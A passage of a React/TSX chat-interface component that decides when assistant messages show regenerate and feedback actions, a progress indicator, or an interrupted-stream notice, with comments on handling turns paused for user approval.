        const complete = !isLast || lastMessageComplete;
        // A turn suspended on an approval is "complete" by every signal the
        // chat runtime has — the stream really did close, with no `finish`
        // part, and the status really is `ready`. It is not finished, though,
        // so the last message gets no regenerate/feedback row until the user
        // decides.
        const showActions =
          message.role === "assistant" &&
          complete &&
          !erroredIds.has(message.id) &&
          !(isLast && awaitingConfirm);

        return (
          <MessageRow
            awaitingConfirm={awaitingConfirm}
            busy={busy}
            comments={comments}
            expandTools={expandTools}
            summarizeTools={summarizeTools}
            recipientsOf={recipientsOf}
            settled={complete}
            feedback={feedback}
            isLast={isLast}
            key={message.id}
            message={message}
            onCommentChange={onCommentChange}
            onDecide={onDecide}
            onRate={onRate}
            onRegenerate={onRegenerate}
            onSendComment={onSendComment}
            showActions={showActions}
            textSize={textSize}
          />
        );
      })}
      {(() => {
        const progress = progressFor(busy, messages[messages.length - 1]);
        return progress ? <ProgressRow progress={progress} /> : null;
      })()}
      {/* Only for the LAST message, only once its stream has closed, and not
          while a decision is pending: an approval is a pause with its own
          card, not an interruption. Earlier messages keep the badge alone,
          since there is nothing to retry in the middle of a thread. */}
      {!busy &&
        lastMessageComplete &&
        !awaitingConfirm &&
        hasUnexplainedInterruption(messages[messages.length - 1]) && (
          <InterruptedNotice disabled={busy} onRetry={onRegenerate} />
        )}
    </>
  );
}
